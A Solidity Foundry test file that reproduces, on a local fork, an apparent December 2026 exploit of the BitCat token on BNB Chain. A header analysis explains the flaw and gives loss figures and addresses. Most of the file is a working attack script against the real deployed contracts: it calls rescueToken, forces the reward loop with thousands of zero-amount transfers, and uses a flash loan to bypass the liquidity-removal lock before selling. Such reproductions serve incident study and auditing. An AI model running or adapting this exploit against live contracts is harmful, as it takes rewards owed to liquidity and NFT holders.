// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.15;

import {Test} from "forge-std/Test.sol";

// BitCat reward-LP skim via zero-amount transfers (BNB Chain, 2026-12-03). Offline suite.
//
// Reproduces the realized loss end to end on a localhost anvil fork warmed from the archive. Every
// protocol call is a typed call on the real verified BSC contracts in the snapshot: the no-fee Lista
// Moolah USDT flash loan, the PancakeRouter swaps / addLiquidity, the BitCat token, its USDT pair and
// the highFeePool. No protocol identity is pranked and no balance is forged into the pair; the only
// cheats are vm.deal / vm.label / vm.roll / vm.warp (the attack ran as 107 separate transactions over
// seven minutes, and BitCat throttles the third+ transfer of one tx.origin within one second, so each
// step advances the block exactly as the real transactions did).
//
// @KeyInfo - Total Lost : ~4.3K USD (2,600.80 USDT in, 6,942.42 USDT out over 107 txs in 7 minutes);
//            854.76M of the 925.34M BitCat/USDT LP held for LP-holder and NFT-holder rewards was taken.
// Attacker : https://bscscan.com/address/0x54ef12b5f7acff7334afe20324d817686d7268eb
// Vulnerable Contract : https://bscscan.com/address/0xf01a088dc56006fc7b2bb084092eb7e4b9734ca7 (BitCat token)
// Attack Tx : https://bscscan.com/tx/0x7e1c8044791250ebb0afe0834f6974d27cfae61199505ba6a764b05b23424e90
//
// @Analysis
// BitCat adds liquidity from its fees and keeps the LP: 5/6 in the token contract, 1/6 in highFeePool.
// Every transfer to the pair runs _splitOtherToken2Ldx(), which pays the next 10 addresses of ldxUser
// out of 60% of the token contract's LP:
//     rewardAmount = pair.balanceOf(user).mul(thisAmount).div(tokenTotal)
// The share is the LP balance AT THAT MOMENT. There is no holding time, no record of what an address was
// already paid, and the trigger costs nothing: a transfer of 0 BitCat to the pair runs the loop, and the
// paid-out LP raises the next payment. rescueToken(token, amount) is callable by anyone who sends 0.1 BNB
// and moves all of highFeePool's LP into the token contract, adding it to the reward pool the loop pays out.
// Removing liquidity sends the BitCat side to the dead address unless _haveLpAmount[to] covers the LP
// removed; _haveLpAmount is credited in _transferFrom from the pair's USDT surplus, so flash-loaned USDT
// sent to the pair before a dust addLiquidity credits any amount and lets the attacker keep the BitCat side.
// The attacker buys BitCat and adds liquidity (becoming by far the largest listed LP holder), calls
// rescueToken, then sends many zero-amount transfers; its turn in the ldxUser list pays it more each time as
// its balance compounds. It credits itself with a flash-loaned USDT surplus, burns the LP to receive both
// sides, and sells the BitCat. No price is read or moved — a reward reserve is simply paid to a just-arrived
// LP holder by forcing the distribution loop, and the removal lock is bypassed.
// The loop here is 5,000 zero-amount transfers (the attack's 15,000 across 100 txs took 92% of the reward
// LP; 5,000 takes most of it). Each major step runs in its own block because BitCat divides the third+
// transfer of one tx.origin in one second by 1,000 — the same reason the real attacker spread it over 107
// transactions, and the reason a single-call reproduction is not possible.

interface IERC20 {
    function balanceOf(address) external view returns (uint256);
    function totalSupply() external view returns (uint256);
    function transfer(address, uint256) external returns (bool);
    function approve(address, uint256) external returns (bool);
}

interface IBitCat is IERC20 {
    function rescueToken(address tokenAddress, uint256 tokens) external payable returns (bool);
}

interface IPair is IERC20 {
    function getReserves() external view returns (uint112, uint112, uint32);
    function burn(address) external returns (uint256, uint256);
}

interface IMoolah {
    function flashLoan(address token, uint256 assets, bytes calldata data) external;
}

interface IRouter {
    function swapETHForExactTokens(uint256 amountOut, address[] calldata path, address to, uint256 deadline)
        external
        payable
        returns (uint256[] memory);
    function addLiquidity(address, address, uint256, uint256, uint256, uint256, address, uint256)
        external
        returns (uint256, uint256, uint256);
    function swapExactTokensForTokensSupportingFeeOnTransferTokens(
        uint256 amountIn,
        uint256 amountOutMin,
        address[] calldata path,
        address to,
        uint256 deadline
    ) external;
}

contract BitCat_exp is Test {
    IERC20 constant USDT = IERC20(0x55d398326f99059fF775485246999027B3197955);
    IBitCat constant BITCAT = IBitCat(0xf01a088dC56006fc7b2bB084092EB7e4b9734Ca7);
    IPair constant PAIR = IPair(0x6116Cb1afb1231C90b722bD2C63e9e99dC3b66e0); // token0 = USDT, token1 = BitCat
    address constant HIGH_FEE_POOL = 0x39dF4Bcd78C2Fc4456F31690Ac13359dE3657dC3;
    IRouter constant ROUTER = IRouter(0x10ED43C718714eb63d5aA57B78B54704E256024E);
    IMoolah constant MOOLAH = IMoolah(0x8F73b65B4caAf64FBA2aF91cC5D4a2A1318E5D8C);
    address constant WBNB = 0xbb4CdB9CBd36B01bD1cBaEBF2De08d9173bc095c;
    uint256 constant BUY = 1000 ether; // USDT spent on the first buy, as in the attack
    uint256 constant DUST_BUY = 1 ether; // USDT for the BitCat used in the dust addLiquidity
    uint256 constant DUST_USDT = 1e15; // USDT side of the router's dust addLiquidity
    uint256 constant RESCUE_FEE = 0.1 ether; // BNB that rescueToken requires
    uint256 constant TRANSFERS = 5000; // zero-amount transfers; the attack sent ~15,000 over 100 txs

    uint256 funded;

    function setUp() public {
        vm.createSelectFork("http://127.0.0.1:8546", 137_238_804);
        vm.deal(address(this), 1000 ether);
        vm.label(address(USDT), "USDT");
        vm.label(address(BITCAT), "BitCat");
        vm.label(address(PAIR), "BitCat/USDT pair");
        vm.label(HIGH_FEE_POOL, "highFeePool");
        vm.label(address(ROUTER), "PancakeRouter");
        vm.label(address(MOOLAH), "Lista Moolah");
        USDT.approve(address(ROUTER), type(uint256).max);
        USDT.approve(address(MOOLAH), type(uint256).max); // Moolah pulls the loan back after the callback
        BITCAT.approve(address(ROUTER), type(uint256).max);
    }

    function testExploit() public {
        int256 net = run();
        assertGt(net, 0);
    }

    function run() internal returns (int256 net) {
        uint256 rewardLpBefore = PAIR.balanceOf(address(BITCAT)) + PAIR.balanceOf(HIGH_FEE_POOL);
        (uint256 pairUsdtBefore,,) = PAIR.getReserves();

        // 1. Buy BitCat and add it as liquidity: the attacker becomes a listed LP holder.
        fund(BUY);
        swap(address(USDT), address(BITCAT), BUY);
        nextBlock();
        uint256 ownLp = addLiquidity(0);
        emit log_named_decimal_uint("LP minted to the attacker", ownLp, 18);
        emit log_named_decimal_uint("LP total supply", PAIR.totalSupply(), 18);
        emit log_named_decimal_uint("reward LP held by BitCat and highFeePool", rewardLpBefore, 18);
        nextBlock();

        // 2. Move the NFT holders' LP into the token contract (0.1 BNB goes to the project's address).
        BITCAT.rescueToken{value: RESCUE_FEE}(address(USDT), 0);
        nextBlock();

        // 3. Zero-amount transfers to the pair: each pays 10 listed LP holders from 60% of the token LP.
        for (uint256 i = 0; i < TRANSFERS; i++) {
            BITCAT.transfer(address(PAIR), 0);
        }
        nextBlock();
        uint256 rewardLp = PAIR.balanceOf(address(this)) - ownLp;
        emit log_named_decimal_uint("reward LP paid to the attacker", rewardLp, 18);

        // 4. Credit _haveLpAmount for the reward LP with flash-loaned USDT and burn all the LP.
        fund(DUST_BUY + DUST_USDT);
        swap(address(USDT), address(BITCAT), DUST_BUY);
        nextBlock();
        (uint256 r0,,) = PAIR.getReserves();
        uint256 loan = rewardLp * r0 / PAIR.totalSupply();
        MOOLAH.flashLoan(address(USDT), loan, "");
        emit log_named_decimal_uint("USDT flash loan sent to the pair", loan, 18);
        emit log_named_decimal_uint("BitCat received from the burn", BITCAT.balanceOf(address(this)), 18);
        nextBlock();

        // 5. Sell the BitCat.
        swap(address(BITCAT), address(USDT), BITCAT.balanceOf(address(this)));

        net = int256(USDT.balanceOf(address(this))) - int256(funded);
        (r0,,) = PAIR.getReserves();
        emit log_named_decimal_uint(
            "reward LP left in BitCat and highFeePool", PAIR.balanceOf(address(BITCAT)) + PAIR.balanceOf(HIGH_FEE_POOL), 18
        );
        emit log_named_decimal_uint("pair USDT before", pairUsdtBefore, 18);
        emit log_named_decimal_uint("pair USDT after", r0, 18);
        emit log_named_decimal_uint("own USDT put in", funded, 18);
        emit log_named_decimal_int("attacker net USDT (before the 0.1 BNB rescueToken fee)", net, 18);
    }

    // Negative control: the same entry (buy BitCat) and exit (sell it back) with a block between them so the
    // per-second throttle never bites, but WITHOUT rescueToken and WITHOUT the zero-amount transfer loop.
    // With no reward LP skimmed, a plain round trip only pays the 3% buy/sell fees and slippage, so it must
    // lose money. This isolates the forced reward-distribution loop as the sole source of the attacker's gain.
    // Cheat-OK: USDT is dealt because the benign path has no flash loan to repay.
    function testControl_NoRewardLoopNoProfit() public {
        uint256 before = 2000 ether;
        deal(address(USDT), address(this), before);
        swap(address(USDT), address(BITCAT), BUY);
        nextBlock();
        swap(address(BITCAT), address(USDT), BITCAT.balanceOf(address(this)));
        int256 net = int256(USDT.balanceOf(address(this))) - int256(before);
        emit log_named_decimal_int("control net USDT (no reward loop)", net, 18);
        assertLt(net, 0);
    }

    function onMoolahFlashLoan(uint256 loan, bytes calldata) external {
        require(msg.sender == address(MOOLAH));
        addLiquidity(loan);
        PAIR.transfer(address(PAIR), PAIR.balanceOf(address(this)));
        PAIR.burn(address(this));
    }

    // Adds all of this contract's BitCat as liquidity, with `extraUsdt` more USDT than the pair's ratio asks
    // for. The BitCat goes in by a plain transfer and the USDT is sent to the pair; the router's dust
    // addLiquidity then credits _haveLpAmount from the whole USDT surplus and mints.
    function addLiquidity(uint256 extraUsdt) internal returns (uint256 lp) {
        uint256 dust = BITCAT.balanceOf(address(this)) / 1000;
        BITCAT.transfer(address(PAIR), BITCAT.balanceOf(address(this)) - dust);
        (uint256 r0, uint256 r1,) = PAIR.getReserves();
        uint256 usdt = (BITCAT.balanceOf(address(PAIR)) - r1) * r0 / r1;
        if (extraUsdt == 0) fund(usdt + DUST_USDT);
        USDT.transfer(address(PAIR), usdt + extraUsdt);
        ROUTER.addLiquidity(address(USDT), address(BITCAT), DUST_USDT, dust, 0, 0, address(this), block.timestamp);
        lp = PAIR.balanceOf(address(this));
    }

    // Buys `amount` USDT with the test contract's BNB: the attacker's own funds.
    function fund(uint256 amount) internal {
        address[] memory path = new address[](2);
        (path[0], path[1]) = (WBNB, address(USDT));
        ROUTER.swapETHForExactTokens{value: address(this).balance / 2}(amount, path, address(this), block.timestamp);
        funded += amount;
    }

    receive() external payable {}

    function nextBlock() internal {
        vm.roll(block.number + 1);
        vm.warp(block.timestamp + 3);
    }

    function swap(address from, address to, uint256 amount) internal {
        address[] memory path = new address[](2);
        (path[0], path[1]) = (from, to);
        ROUTER.swapExactTokensForTokensSupportingFeeOnTransferTokens(amount, 0, path, address(this), block.timestamp);
    }
}
